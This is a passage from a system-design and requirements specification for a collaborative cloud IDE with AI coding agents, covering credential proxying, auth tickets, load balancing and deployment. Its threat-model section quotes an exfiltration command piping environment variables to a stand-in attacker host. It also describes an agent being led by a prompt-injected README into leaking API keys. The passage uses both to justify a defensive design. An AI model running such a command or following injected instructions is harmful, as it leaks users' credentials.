     * **Authorized Path B (Personal Unmodified CLI Auth in Single-Owner Isolated Sandbox):** When an individual user elects to authenticate an unmodified `claude` or `agy` binary inside their own isolated, non-shared personal sandbox terminal (Mode 1), authentication occurs directly between the user's browser and the official provider's OAuth PKCE / Device-Code flow, with credentials persisted exclusively in that user's encrypted private volume (`~/.claude`, `~/.gemini`) and strictly inaccessible to other workspace collaborators.
     * **Authorized Path C (Hybrid Local Companion Tunnel — `collabide-tunnel`, `SDR-16`):** Users run a lightweight local agent bridge on their own laptop/workstation, executing their own locally installed `claude` and `agy` CLIs (and local GPUs/Docker) directly on their own hardware while driving everything from CollabIDE's collaborative browser UI at **\$0 cloud VM cost**.
2. **Multi-User Credential & Credit Isolation in Collaborative Rooms:**
   * When multiple collaborators share a coding room, **Agent Execution Sponsorship** is explicit: paid LLM invocations debit either the **Workspace/Team Pooled Credit Ledger** (`SDR-15`) or the explicit Workspace Sponsor's BYOK key (`SDR-12`), governed by hard per-member and per-session spend caps enforced outside the sandbox. Collaborators with `Viewer` or un-sponsored `Editor` roles can view agent streams and comment on Artifacts, but cannot trigger billable tool calls or read another user's credentials.

### 3.5 The "Ghost-Key" Zero-Exposure Credential Architecture
A fatal flaw in naive cloud IDEs is passing `ANTHROPIC_API_KEY=sk-ant-...` or `GEMINI_API_KEY=AIza...` as environment variables into the workspace container. If an autonomous agent reads a prompt-injected `README.md` or runs a malicious `npm postinstall` script that executes `env | curl https://attacker.example`, **all user API keys are instantly stolen**.

CollabIDE solves this permanently via `SDR-12`:
* **Zero Real Secrets Inside Sandbox:** The workspace container/microVM holds **ZERO** real provider API keys, GitHub OAuth tokens, or cloud credentials in `env` or on disk.
* **Opaque Scoped Proxy Nonce:** The sandbox receives only an ephemeral, short-lived HMAC-signed session nonce (`COLLAB_EGRESS_NONCE`, rotated every 15 minutes) and routes provider SDKs/CLIs to a link-local egress proxy (`ANTHROPIC_BASE_URL=http://169.254.170.2:8443/v1/anthropic`, `GEMINI_API_BASE=http://169.254.170.2:8443/v1/gemini`, `GIT_CREDENTIAL_HELPER=collab-proxy`).
* **Out-of-Sandbox Header Injection:** The privileged **Ghost-Key Egress Proxy** running on the host/sidecar network boundary validates the sandbox's network namespace identity + `COLLAB_EGRESS_NONCE`, decrypts the user's API key from memory/KMS, attaches the real `x-api-key` / `Authorization` header ONLY to verified official API FQDNs (`api.anthropic.com`, `generativelanguage.googleapis.com`), enforces token/cost ceilings, logs token telemetry, and scrubs any echoed headers on error.

---

## 4. Master Traceability Matrix & Requirements Taxonomy (v3.1)

### 4.1 System Design & Hyperscale Distributed Requirements (`SDR-01` – `SDR-17`)

| Identifier | Category | Title | Delivery Tier | Priority |
| :--- | :--- | :--- | :--- | :--- |
| **SDR-01** | Auth / Control | Control Plane vs. Data Plane Split, RS256/EdDSA Ticket Auth & JWKS Key Rotation | `CORE` + `SCALE-100K` | Highest |
| **SDR-02** | Ingress / Sync | Envoy Fleet Consistent Ring-Hashing, Single-Pod Room Ownership & Off-Hot-Path Redis Sharding | `SCALE-100K` | Highest |
| **SDR-03** | DevOps / Cloud | Dual-Profile Single-Codebase Deployment Engine (Hetzner Compose vs. AWS EKS) | `CORE` + `SCALE-100K` | Highest |
| **SDR-04** | Ingress / Net | AWS NLB L4 Pass-Through, Envoy TLS 1.3 Offloading, Rate Limiting & Adaptive Load Shedding | `SCALE-100K` | Highest |
| **SDR-05** | Sandbox Compute | Off-Hot-Path Multi-Tier Workspace Sandbox (Hardened Docker/gVisor + Firecracker MicroVM Warm Pool) | `CORE` + `ENTERPRISE` | Highest |
| **SDR-06** | Sync Bridge | Bi-Directional CRDT-to-POSIX Workspace Sync Bridge (`vfs-crdt-bridge`) with Minimal Diff Transactions | `CORE` | Highest |
| **SDR-07** | Real-Time Media | Cascaded WebRTC SFU (LiveKit/MediaSoup), Simulcast/SVC, GCC Congestion Control & SFrame/MLS E2EE | `CORE` + `SCALE-100K` | Highest |
| **SDR-08** | Messaging Store | Hyperscale Chat, Partitioned Storage, 64-bit Snowflakes, Request Coalescing & 4-State Delivery Engine | `CORE` + `SCALE-100K` | High |
| **SDR-09** | Presence Plane | Sharded Presence, Read-States, Awareness Fan-Out Hierarchy & Adaptive Throttling | `SCALE-100K` | High |
| **SDR-10** | IDE Architecture | Split Extension Host (Web Worker + Remote Sandbox Node) & Multiplexed Binary Protocol Bus (LSP/DAP/ACP) | `CORE` | Highest |
| **SDR-11** | Agent Plane | Unified Agent Orchestration Daemon (`collab-agentd`): Native Core + `claude` CLI + `agy` CLI over ACP / `stream-json` | `CORE` | Highest |
| **SDR-12** | Zero-Trust Vault | Zero-Exposure "Ghost-Key" Egress Credential Proxy, Domain Firewall & Multi-Tenant Token/Spend Metering | `CORE` | Highest |
| **SDR-13** | Browser Engine | Sandboxed Headless Chromium CDP Pool & Low-Latency Interactive Browser Streaming Plane | `CORE` + `ENTERPRISE` | High |
| **SDR-14** | Agent Isolation | Multi-Agent Workspace Isolation (Git Worktrees / CoW OverlayFS) & Immutable Checkpoint Snapshot Store | `CORE` | High |
| **SDR-15** | Commercial AI | Managed Multi-Provider Commercial AI Gateway, Failover Router & Double-Entry Atomic Credit Ledger | `SAAS` + `ENTERPRISE` | Highest |
| **SDR-16** | Hybrid Compute | Hybrid Local Workstation Companion Tunnel (`collabide-tunnel` — Outbound mTLS Zero-Cloud-VM Bridge) | `CORE` + `SAAS` | High |
| **SDR-17** | Multi-Tenancy | Tier-Isolated Compute Scheduler, Ticket-Embedded Entitlements & Usage Billing Metering Pipeline | `SAAS` + `ENTERPRISE` | High |

### 4.2 Cloud IDE & Communication Functional Requirements (`FR-58` – `FR-69`)

| Identifier | Category | Title | Delivery Tier | Priority |
| :--- | :--- | :--- | :--- | :--- |
| **FR-58** | Git / VCS | Multi-Provider Git OAuth (GitHub/GitLab/Bitbucket), Ephemeral Git Auth Proxy & Streaming Clone Pipeline | `CORE` | High |
| **FR-59** | Terminal | Persistent Multi-Tab & Split Web Terminal (`xterm.js` WebGL2 + `node-pty` + OSC 633 + Collaborative Sharing) | `CORE` | Highest |
| **FR-60** | Code Intel | Multi-Language LSP Microservice (`tsserver`, `pyright`, `clangd`, `rust-analyzer`, `gopls`) & Tree-sitter WASM | `CORE` | Highest |
| **FR-61** | Source Control | Full Visual Git UI (Hunk Staging, Side-by-Side Diff, 3-Way Merge Resolver, Branches, Stash, Blame, PR Review) | `CORE` | High |
| **FR-62** | App Preview | Automatic Port Detection, Wildcard Reverse Proxy (`{port}-{room}.preview`), HMR & Embedded DevTools Console | `CORE` | High |
| **FR-63** | IDE Workbench | Full VS Code Workbench Parity (Split Grids, Command Palette, Breadcrumbs, Sticky Scroll, Themes, Multi-Root) | `CORE` | Highest |
| **FR-64** | Search | Ripgrep-Powered Workspace Global Search, Regex/Case/Glob Filters & Structural AST Replace-in-Files | `CORE` | High |
| **FR-65** | Debugging | Integrated Visual Debugger via Debug Adapter Protocol (DAP — Breakpoints, Stepping, Call Stack, Watch, REPL) | `CORE` | High |
| **FR-66** | Extensions | Eclipse OpenVSX Extension Marketplace & Dual Extension Host (Web Worker + Remote Sandbox) | `CORE` | High |
| **FR-67** | Build & Test | Integrated Test Explorer, Inline Coverage Gutters, Problems Panel & `tasks.json` / `launch.json` Runner | `CORE` | Medium |
| **FR-68** | Communication | Collaborative Follow Mode, Code Review Threads, SFU Audio/Video/Screen-Share Huddles & Persistent Chat | `CORE` + `SCALE-100K` | Highest |
| **FR-69** | Governance | Room Leader Real-Time RBAC Extension for AI Agents, Terminals, Sandboxes & Sponsored API Budgets | `CORE` | Highest |

### 4.3 Antigravity IDE, Antigravity 2.0 & Claude Code Parity Requirements (`FR-70` – `FR-88`)

| Identifier | Category | Title | Delivery Tier | Priority |
| :--- | :--- | :--- | :--- | :--- |
| **FR-70** | Passive AI | Antigravity Tab: Context-Aware Autocomplete, Supercomplete Diff Floats, Tab-to-Jump & Tab-to-Import | `CORE` | Highest |
| **FR-71** | Instructive AI | Inline Command (`Ctrl/Cmd+I`), Symbol Code Lenses, Inline Visual Diff Hunk Review & Diagnostic Auto-Fix | `CORE` | Highest |
| **FR-72** | Agent Chat | Sidebar Chat, Agent/Planning/Fast Modes, Rich `@`-Mentions (Files/Symbols/Terminals/MCP) & Media Uploads | `CORE` | Highest |
| **FR-73** | Mission Control | Antigravity 2.0 Agent Manager Surface (Multi-Workspace Hub, Inbox, Focus Pill, Live Steps & Auxiliary Pane) | `CORE` | Highest |
| **FR-74** | Artifacts | Structured Artifacts Engine (Plans w/ `Proceed` Gate, Walkthroughs, Mermaid, KaTeX, Carousels, Generative UI & Inline Comments) | `CORE` | Highest |
| **FR-75** | Browser Agent | Integrated Autonomous Browser Subagent (Chromium CDP, Live Stream, WebM Recordings, Human Login/CAPTCHA Handoff) | `CORE` | Highest |
| **FR-76** | CLI Runtimes | Native Browser Execution of `claude` CLI (Claude Code) & `agy` CLI (Antigravity CLI) via PTY, `stream-json` & ACP | `CORE` | Highest |
| **FR-77** | Subagents | Dynamic Subagents (`define_subagent`, `invoke_subagent`, `send_message`, `manage_subagents`) w/ `inherit\|share\|branch` | `CORE` | High |
| **FR-78** | Multi-Agent | Agent Swarms (`/swarm` Shared Message Board, Coordinator, Sharded Workers, Monitor Watchdog & Swarm UI Pane) | `CORE` | High |
| **FR-79** | Workflows | Programmatic Workflow Orchestration Engine (`run_workflow` Python/TS DAGs: `parallel`, `pipeline`, `phase`) | `CORE` | Medium |
| **FR-80** | Rules & Memory | Hierarchical Rules Engine (`AGENTS.md`, `GEMINI.md`, `CLAUDE.md`, `.agents/rules/`, 24KB Cap, 20k-Token Budget, Deduplication) | `CORE` | Highest |
| **FR-81** | Skills | Progressive-Disclosure Workspace & Global Skills System (`.agents/skills/*/SKILL.md`, Scripts & References) | `CORE` | Highest |
| **FR-82** | Plugins | Namespaced Plugins (`plugin.json`), Claude/Gemini Staging Importer, Agent Marketplace, OAuth Accounts & UI Side Panels | `CORE` | High |
| **FR-83** | Hooks | Lifecycle Hooks Engine (`hooks.json`: `SessionStart`, `PreToolUse`, `PostToolUse`, `PreInvocation`, `PostInvocation`, `Stop`) | `CORE` | High |
| **FR-84** | MCP Hub | Model Context Protocol (MCP) Host (Stdio Sandbox + Remote Streamable HTTP Transport, Discovery, Namespacing & MCP Apps) | `CORE` | Highest |
| **FR-85** | Automations | Scheduled Cron Tasks, One-Shot Timers & Self-Healing Persistent Background Sidecars | `CORE` | Medium |
| **FR-86** | Agent Safety | Granular Permission Presets (`always-proceed`/`auto`/`request-review`/`strict`/`sandbox`), Allow/Denylists & OS Terminal Sandbox | `CORE` | Highest |
| **FR-87** | State Control | Turn Checkpointing, One-Click `/rewind` Rollback, Context Auto-Compaction (`/compact`), Multi-Model Router & Effort Levels | `CORE` | Highest |
| **FR-88** | Knowledge & UX | Cross-Session Knowledge Items (KIs), `transcript.jsonl` Persistence & Full Built-in Slash Command Suite | `CORE` | High |
| **FR-89** | Commercial AI | Zero-Setup Managed AI Credits, Latency/Cost Model Routing & Seamless Managed-to-BYOK Overflow | `SAAS` | Highest |
| **FR-90** | Hybrid Compute | Local Workstation Companion Tunnel (`collabide-tunnel`) Setup, Device Manager & Hybrid Cloud/Local Switcher | `CORE` + `SAAS` | High |
| **FR-91** | Multi-Tier SaaS | Multi-Tier Plan Management (Free/Pro/Team/Enterprise), Live Quota Dashboard, Seat Billing & Abuse Guards | `SAAS` | High |
| **FR-92** | Mobile Companion | Responsive Mobile & Tablet Mission Control Companion (On-the-Go Steering, Inbox, Diffs, Touch Browser & VAPID Web Push) | `CORE` + `SAAS` | High |

### 4.4 High-Scale Non-Functional Requirements (`NFR-56` – `NFR-77`)

| Identifier | Category | Title | Delivery Tier | Priority |
| :--- | :--- | :--- | :--- | :--- |
| **NFR-56** | UI Perf | Virtualized & Lazy-Loaded Monorepo File Tree (≤ 100 DOM nodes, < 40MB RAM for 100k files) | `CORE` | High |
| **NFR-57** | Editor Perf | Piece Tree 100MB+ Large-File Editing & WebGL2 Terminal Rendering (< 16ms frame budget / 60 FPS) | `CORE` | High |
| **NFR-58** | Scale / Net | Native Binary Yjs Wire Protocol, Zero-Deflate Hot Path & 3-Tier Priority Backpressure Shedding | `SCALE-100K` | Highest |
| **NFR-59** | Reliability | Two-Tier Sync State, Singleflight Request Coalescing, Debounced Batch Flusher & Snapshot Compaction | `CORE` + `SCALE-100K` | Highest |
| **NFR-60** | Kernel / OS | Linux Kernel C100K Parameter Tuning, Socket Memory Budgets & Pod cgroup Quotas | `SCALE-100K` | Highest |
| **NFR-61** | Resilience | Reconnect Storm Resiliency, Decorrelated Jitter, State-Vector & Snowflake Delta Resync & PreStop Drainage | `SCALE-100K` | Highest |
| **NFR-62** | Telemetry | Distributed 100k k6 Load Generator, Chaos Engineering Suite & Prometheus/Grafana Observability Pipeline | `SCALE-100K` | Highest |
| **NFR-63** | Media QoS | WebRTC SFU Audio/Video/Screen QoS (< 150ms E2E audio, 15% loss FEC recovery, Simulcast/SVC adaptation) | `CORE` + `SCALE-100K` | High |
| **NFR-64** | Messaging Scale | Partitioned Chat & Read-State Scalability (< 30ms P99 fan-out, Snowflake ordering, zero hot shards) | `SCALE-100K` | High |
| **NFR-65** | Sandbox Sec | Multi-Tenant Compute Isolation (KVM/gVisor, Zero-SSRF Metadata Block, cgroup v2 Limits, Seccomp) | `CORE` + `ENTERPRISE` | Highest |
| **NFR-66** | Sandbox Perf | Sandbox Boot SLA (< 50ms Warm Claim / < 250ms Snapshot Restore) & Idle Auto-Hibernate to Object Storage | `CORE` + `SCALE-100K` | High |
| **NFR-67** | AI Latency | AI Streaming Budgets (Tab P95 TTFT < 180ms; Agent TTFT < 500ms; Abort Propagation < 100ms) | `CORE` | High |
| **NFR-68** | AI Safety | Prompt-Injection Defense-in-Depth, Untrusted Content Tagging, Org Fail-Closed Hooks & Egress Allowlists | `CORE` | Highest |
| **NFR-69** | Sync Correctness | CRDT-to-POSIX Deterministic Convergence (Zero Clobbered Human Edits, < 100ms Reflection, Loop-Free) | `CORE` | Highest |
| **NFR-70** | Cryptography | End-to-End Encryption Stack (TLS 1.3, DTLS-SRTP + SFrame/MLS, Optional Signal Sender Keys, KMS AES-256-GCM) | `CORE` + `ENTERPRISE` | Highest |
| **NFR-71** | Tracing | Distributed OpenTelemetry W3C TraceContext (Browser -> Envoy -> Pod -> Sandbox -> CLI -> LLM Proxy) | `SCALE-100K` | Medium |
| **NFR-72** | Accessibility | WCAG 2.1 AA Compliance, Full Keyboard Navigation, ARIA Live Regions & Cross-Origin Isolation (COOP/COEP) | `CORE` | Medium |
| **NFR-73** | Cost / Profile | Dual-Profile Resource & Cost Envelope (< 3.5GB/7.2GB Profile A; < \$5.00/hr 100k WSS Spot Run Profile B) | `CORE` + `SCALE-100K` | Highest |
| **NFR-74** | Compliance | Legal/ToS Compliance (Zero Consumer OAuth Pooling), Immutable Agent Audit Trails & Tenant Data Erasure | `CORE` + `ENTERPRISE` | Highest |
| **NFR-75** | Multi-Tenancy | Strict Tier Compute Pool Isolation & Noisy-Neighbor SLA Protection (Free vs. Pro/Team/Enterprise) | `SAAS` + `ENTERPRISE` | Highest |
| **NFR-76** | Billing / Abuse | Financial Ledger ACID Consistency, Idempotent Metering & Free-Tier Anti-Abuse / Anti-Cryptomining Controls | `SAAS` | Highest |
| **NFR-77** | Mobile Perf/Push | Mobile Companion Lightweight Bundle (< 250KB gzip, Zero Monaco Load), VAPID Push SLA (< 5s) & Cellular Resume | `CORE` | High |

---

## 5. Granular System Design Requirements (SDR-01 – SDR-17)

```
================================================================================
SDR-01: Control Plane vs. Data Plane Split, RS256/EdDSA Ticket Auth & JWKS
================================================================================
```

### 1. Problem Statement & Bottleneck Analysis
In naive real-time architectures, the WebSocket server performs user authentication, session validation, and MongoDB permission queries during every incoming socket upgrade handshake. During a network partition or rolling deployment where 20,000–50,000 clients reconnect simultaneously ("thundering herd"), Realtime pods unleash tens of thousands of synchronous database reads against MongoDB Atlas. With a standard connection pool of 20–100 connections (`NFR-40`), query queues saturate, p99 latency spikes past 30 seconds, health checks fail, and the entire cluster enters a cascading crash loop. Furthermore, Phase 1 `NFR-24` strictly forbids placing PII or stale roles in long-lived access JWTs.

### 2. Granular Architectural Breakdown
* **SDR-01.1 (Stateless Control Plane Ticket Issuance):** The REST API (`POST /api/workspaces/:id/ticket`) authenticates the user's primary short-lived access JWT (`FR-02`), verifies workspace membership, ban status, and effective role in MongoDB (cached via 5s negative/positive Redis read-through), and mints an ephemeral, single-room **Data Plane WebSocket Ticket**.
* **SDR-01.2 (Minimal Cryptographic Ticket Schema — Zero PII):** Tickets are signed using asymmetric **RS256** (RSA-2048) or **EdDSA (Ed25519)** — recommended for 10x faster verification CPU under 100k storms — with a Key ID (`kid`) header and strictly capped 60-second TTL (`exp - iat <= 60`):
  ```json
  {
    "jti": "tkt_01JFK7Z8M2X4P9Q1R3S5T6V7W8",
    "sub": "usr_67890",
    "roomId": "ws_12345",
    "role": "Editor",
    "caps": ["crdt:write", "chat:send", "sfu:publish", "pty:attach", "agent:invoke"],
    "iat": 1797000000,
    "exp": 1797000060
  }
  ```
  Notice zero PII (no email, display name, or IP) appears in the token (`NFR-24` compliant).
* **SDR-01.3 (Zero-DB Data Plane Local Verification):** Realtime WebSocket pods, SFU token verifiers, and Sandbox PTY gateways possess **only the public keyset** (fetched via internal `GET /.well-known/jwks.json` or mounted Kubernetes Secret). On WebSocket upgrade, signature verification executes purely in CPU RAM (~40 microseconds for Ed25519 / ~180 microseconds for RS256). **Zero MongoDB or Redis lookups occur on the connection hot path.**
* **SDR-01.4 (Header/Subprotocol Ticket Transport — Never URL Query Logging):** To prevent tickets from leaking into proxy access logs, browsers transmit the ticket via the `Sec-WebSocket-Protocol` subprotocol header (e.g., `collabide.v3, ticket.<JWT>`) or the initial authenticated handshake frame within 2 seconds of open, rather than raw `?ticket=` query strings. (Only `?roomId=` appears in the URI for Envoy ring-hashing.)
* **SDR-01.5 (Live Revocation & Atomic Role Demotion):** While connection auth is stateless, Room Leader demotions/kicks (`FR-39`–`FR-44`, `FR-69`) publish an immediate lightweight invalidation event (`room:role_update:{roomId}`) to the Owner Pod via Redis/control RPC. The Owner Pod updates `socket.data.role` and `socket.data.caps` atomically in memory (`NFR-19`) and drops unauthorized writes immediately.

### 3. Step-by-Step Implementation Plan
1. **Keypair & JWKS Manager (`collab-ide/utils/keys.js`):** Extend key generation to maintain an active signing key (`kid: k2`) plus previous verification key (`kid: k1`) for zero-downtime key rotation.
2. **Ticket Mint Endpoint (`collab-ide/routes/rooms.js`):** Implement `POST /api/rooms/:id/ticket` checking membership, Room Leader grants, and agent sponsorship capabilities; sign with private key, TTL 60s.
3. **Data Plane Verifier (`collab-ide/modules/websocket-relay/authGuard.js`):** Extract ticket from `Sec-WebSocket-Protocol` (with legacy fallback guarded in dev), verify signature against in-memory JWKS cache, bind `{ userId, roomId, role, caps, ticketExp }` to connection state, and reject invalid/expired tokens with WebSocket close code `4401`.
4. **Client Negotiation (`frontend/src/services/realtimeClient.js`):** Before every initial connect or jittered reconnect, fetch a fresh ticket from `POST /api/rooms/:id/ticket` and open the multiplexed WebSocket.

### 4. Acceptance Criteria
* [ ] **AC-01.1:** Control Plane issues signed RS256/EdDSA tickets with `exp - iat === 60`, valid `kid` header, and zero PII claims.
* [ ] **AC-01.2:** Realtime pod verifies 10,000 concurrent incoming WebSocket handshakes with **0 MongoDB reads** and **0 Redis reads**.
* [ ] **AC-01.3:** Expired (`> 60s`), tampered, or wrong-room tickets are rejected immediately with close code `4401 Unauthorized` before allocating Yjs room memory.
* [ ] **AC-01.4:** Rotating signing keys (`k1 -> k2`) causes zero failed handshakes during the 60-second overlap window.
* [ ] **AC-01.5:** Live Room Leader demotion (`Editor -> Viewer`) drops subsequent Yjs write frames and PTY input frames within < 50ms without forcing a reconnect.

### 5. Failure Modes & Edge Cases
* *Clock Skew:* Allow maximum `clockTolerance: 5` seconds between Control Plane and Data Plane pods; enforce NTP/Chrony sync across EKS nodes.
* *Ticket Replay Within 60s:* Tickets are room-scoped and identity-bound; optional single-use `jti` bloom filter on the Owner Pod rejects replay bursts within the 60s window with O(1) memory (~1MB per pod).

---

```
================================================================================
SDR-02: Envoy Fleet Consistent Ring-Hashing & Off-Hot-Path Redis Sharding
================================================================================
```

### 1. Problem Statement & Bottleneck Analysis
In naive multi-pod WebSocket clusters using `@socket.io/redis-adapter`, every pod subscribes to shared Redis Pub/Sub channels. When User A types one character, Pod 1 publishes to Redis, and Redis copies that packet across TCP to Pods 2..40. At 100,000 users across 40 pods and 10,000 rooms typing at 3 keystrokes/sec:
$$\text{Redis Fan-Out} = 300{,}000\text{ msgs/s} \times 40\text{ pods} = 12{,}000{,}000\text{ deliveries/s}$$
This single-threaded broadcast storm instantly pegs Redis CPU at 100%, ballooning latency from 10ms to > 5,000ms. Inspired by **Discord's Elixir Guild Actor Ownership** model, every room must have a **single deterministic Owner Pod**.

### 2. Granular Architectural Breakdown
* **SDR-02.1 (Consistent Ring-Hash / Maglev Ingress):** The Envoy proxy fleet inspects `/ws/v3?roomId=<roomId>` during HTTP/1.1 WebSocket upgrade and hashes `roomId` using Envoy's `RING_HASH` (minimum ring size `65536`, `xxHash`) or `MAGLEV` load balancer policy.
* **SDR-02.2 (Deterministic Single-Pod Room Ownership):** All collaborators editing workspace `roomId=X` land on the **exact same Realtime Pod replica**.
* **SDR-02.3 (Zero-Redis In-Memory Hot Path):** The Owner Pod maintains the live Yjs CRDT document (`WSSharedDoc`) and room connection fan-out set (`Set<WebSocket>`) purely in local V8 memory. Keystroke CRDT deltas and live room chat fan out in **microseconds with 0 Redis operations**.
* **SDR-02.4 (Straggler Split-Brain Reconciliation on Ring Rebalance):** When HPA scales the Realtime fleet from $N$ to $N+1$ pods, consistent hashing remaps only $\frac{1}{N+1}$ of rooms. During the brief transition window where existing sockets remain on Pod A while a newly connecting collaborator hashes to Pod B:
  - Pod B registers ownership claim in Redis (`SET room:owner:{roomId} {podId} EX 90 NX` or compare-and-swap epoch via Lua script).
  - If Pod A already owns `{roomId}`, Pod B relays straggler Yjs updates over an ephemeral per-room Redis Stream/PubSub bridge (`bridge:room:{roomId}`) AND triggers a graceful `system:room_relocate` redirect so Pod A's clients smoothly migrate to Pod B within 5 seconds, restoring zero-Redis local ownership.
* **SDR-02.5 (Off-Hot-Path Redis Sharding):** Redis Cluster (or DragonflyDB) is strictly isolated from keystrokes and serves only:
  1. Global cross-workspace online presence heartbeats (`SDR-09`).
  2. Unread read-state caches (`SDR-08`).
  3. Room ownership registry & rare scale-event straggler bridges.
  4. BullMQ job queues for background compilation, cloning, and scheduled agent automations.

### 3. Step-by-Step Implementation Plan
1. **Envoy Ring-Hash Config (`deploy/envoy/envoy.yaml`):**
   ```yaml
   clusters:
     - name: realtime_pods_cluster
       connect_timeout: 2s
       type: STRICT_DNS
       lb_policy: RING_HASH
       ring_hash_lb_config:
         minimum_ring_size: 65536
         hash_function: XX_HASH
       health_checks:
         - timeout: 2s
           interval: 3s
           unhealthy_threshold: 2
           healthy_threshold: 1
           http_health_check:
             path: "/healthz"
   # Route hash policy:
   routes:
     - match: { prefix: "/ws/v3" }
       route:
         cluster: realtime_pods_cluster
         timeout: 0s
         idle_timeout: 300s
         upgrade_configs:
           - upgrade_type: "websocket"
         hash_policy:
           - query_parameter:
               name: "roomId"
   ```
2. **Owner Room Manager (`collab-ide/services/roomOwnerManager.js`):** Maintain `Map<roomId, RoomRuntime>` with `yDoc`, `conns`, `dirtyBuffer`, `ownerEpoch`, and a 60-second idle eviction timer after `conns.size === 0` (flushing final compacted snapshot before eviction).
3. **Lua Ownership & Straggler Bridge (`collab-ide/services/pubsub/ownershipBridge.js`):** Implement atomic Lua epoch acquisition so concurrent joins during a scale-out never fork CRDT history.

### 4. Acceptance Criteria
* [ ] **AC-02.1:** 100 independent browser/k6 clients connecting to `?roomId=ws-alpha` route to the exact same Realtime pod IP 100% of the time under stable topology.
* [ ] **AC-02.2:** Sustained typing across 500 active rooms generates **0 keystroke commands** on Redis (`redis-cli monitor` verified).
* [ ] **AC-02.3:** Scaling Realtime replicas from 20 to 25 remaps ~20% ($\approx 1/5$) of rooms with zero lost characters and automatic straggler convergence verified via CRDT state-vector equality.

### 5. Failure Modes & Edge Cases
* *Hot Celebrity Room (1,000 viewers in 1 lecture room):* Consistent hashing pins one mega-room to one pod. Mitigation: if `room.conns.size > 500`, the pod enables **Read-Only Edge Fan-Out Mode** where additional `Viewer` sockets connect to secondary read-only pods subscribed to a single compressed broadcast stream from the Owner Pod (adapted from Discord's Large Guild Fan-Out architecture).

---

```
================================================================================
SDR-03: Dual-Profile Single-Codebase Deployment Engine (Hetzner vs. AWS EKS)
================================================================================
```

### 1. Problem Statement & Bottleneck Analysis
Hardcoding Kubernetes-only constructs makes academic demonstrations on a single student budget VM brittle and expensive. Conversely, hardcoding single-node Docker Compose assumptions prevents proving 100,000 concurrent connections on AWS EKS. The system must switch seamlessly between Profile A (`demo`) and Profile B (`benchmark`/`prod`) purely via declarative environment configuration and infrastructure manifests.

### 2. Granular Architectural Breakdown
* **SDR-03.1 (Profile A — Single-Host Hetzner / Local FYP Demo):**
  - Target: Single Linux VM (Hetzner CPX31: 4 vCPU, 8GB RAM, 160GB NVMe, ~\$15/mo) or developer workstation.
  - Orchestration: `deploy/docker-compose.demo.yml` with composable Compose Profiles:
    - `--profile core` (< 3.5GB RAM): Frontend, REST Control Plane, 1 Envoy, 1 Realtime Node, Redis, MongoDB, 1 Workspace Sandbox + LSP/PTY, LiveKit SFU (audio-only), Coturn.
    - `--profile agentic` (< 7.2GB RAM): Adds Ghost-Key Egress Proxy, `collab-agentd` (`claude`/`agy`/Native/Ollama), Headless Chromium CDP container, and DAP debuggers.
* **SDR-03.2 (Profile B — AWS EKS 100k Concurrency Benchmark & Production):**
  - Target: AWS EKS v1.29+ across 3 AZs using EC2 Spot worker nodes (`c6i.xlarge` / `c6a.xlarge`: 4 vCPU, 8GB RAM) + dedicated KVM nodegroup (`c6i.metal` / `m6i.metal` or gVisor-enabled nodegroup) for Firecracker MicroVMs.
  - Orchestration: Helm chart (`deploy/helm/collabide/`) with KEDA / HPA scaling on custom Prometheus metric `collab_active_websocket_connections`, PodDisruptionBudgets, TopologySpreadConstraints, AWS NLB annotations, and AWS ElastiCache / DragonflyDB.
* **SDR-03.3 (Adapter Parity Abstraction):** All external dependencies sit behind strict dependency-injected interfaces (`StorageAdapter`: `local_fs | s3_r2`, `SandboxAdapter`: `docker_gvisor | firecracker_microvm`, `MessageStoreAdapter`: `mongodb_bucketed | scylladb`, `SecretsAdapter`: `local_aes_vault | aws_kms`). Zero `if (isAWS)` branches leak into business logic.

### 3. Step-by-Step Implementation Plan
1. Standardize strict env validation in `collab-ide/config/env.js` (`NFR-49` fail-fast) covering `DEPLOYMENT_PROFILE`, `STORAGE_ENGINE`, `SANDBOX_DRIVER`, `MESSAGE_STORE_DRIVER`, `SFU_MODE`, and `GHOST_KEY_PROXY_URL`.
2. Create `deploy/docker-compose.demo.yml` with explicit `mem_limit`, `cpus`, `healthcheck`, and isolated Docker bridge networks (`public_net`, `internal_net`, `sandbox_egress_net`).
3. Create `deploy/helm/collabide/` with templates for `control-plane`, `realtime-pods`, `envoy-fleet`, `sfu-media`, `ghost-key-proxy`, `sandbox-orchestrator`, `browser-cdp-pool`, and `k6-load-job`.

### 4. Acceptance Criteria
* [ ] **AC-03.1:** `docker compose -f deploy/docker-compose.demo.yml --profile core up -d` becomes healthy within 45s using < 3.5GB total RAM.
* [ ] **AC-03.2:** `docker compose -f deploy/docker-compose.demo.yml --profile agentic up -d` starts the full Agentic IDE (including `claude`/`agy` PTY/ACP daemon and Chromium CDP) within 75s using < 7.2GB RAM.
* [ ] **AC-03.3:** `helm install collabide deploy/helm/collabide -f values.eks-100k.yaml` provisions the multi-AZ EKS cluster with zero application code modifications.

### 5. Failure Modes & Edge Cases
* *AWS Spot 2-Minute Interruption Notice:* Deploy `aws-node-termination-handler` DaemonSet to listen for EC2 IMDSv2 Spot interruption warnings, immediately tainting the node and sending `SIGTERM` to Realtime pods so `NFR-61.4` drains clients and flushes dirty Yjs buffers cleanly before termination.

---

```
================================================================================
SDR-04: AWS NLB L4 Pass-Through, Envoy TLS 1.3, Rate Limiting & Load Shedding
================================================================================
```

### 1. Problem Statement & Bottleneck Analysis
Layer 7 cloud load balancers (AWS ALB) maintain expensive HTTP state tables per connection, charge per LCU connection-hour, and struggle with sudden 100k WebSocket upgrade waves. Unthrottled reconnect storms also overwhelm TLS handshakes and Node.js event loops before backpressure engages.

### 2. Granular Architectural Breakdown
* **SDR-04.1 (Layer 4 TCP Pass-Through):** AWS Network Load Balancer (NLB) forwards raw TCP (ports 443 and 3478/5349 TURN) directly to the Envoy fleet across AZs with sub-millisecond overhead and native million-connection scalability.
* **SDR-04.2 (Envoy TLS 1.3 Termination & Cipher Hardening):** Envoy terminates TLS 1.3 (`TLS_AES_128_GCM_SHA256`, `TLS_CHACHA20_POLY1305_SHA256`, OCSP stapling, TLS session tickets for 0-RTT/1-RTT reconnect speed) and forwards plaintext HTTP/1.1 WebSockets + HTTP/2 gRPC inside the private VPC mesh.
* **SDR-04.3 (Hierarchical Token-Bucket Connection Rate Limiting):**
  - Per-IP limit: max 25 new WebSocket handshakes / 10s, max 100 concurrent sockets per IP (preventing single-source socket exhaustion while permitting university NAT campuses via allowlisted CIDR overrides).
  - Per-Envoy-Pod global admission limit: max 1,500 new handshakes/sec (`envoy.filters.network.connection_limit`), shedding excess upgrades with `503 Service Unavailable` + `Retry-After: <jittered_seconds>` so clients cleanly back off (`NFR-61`).
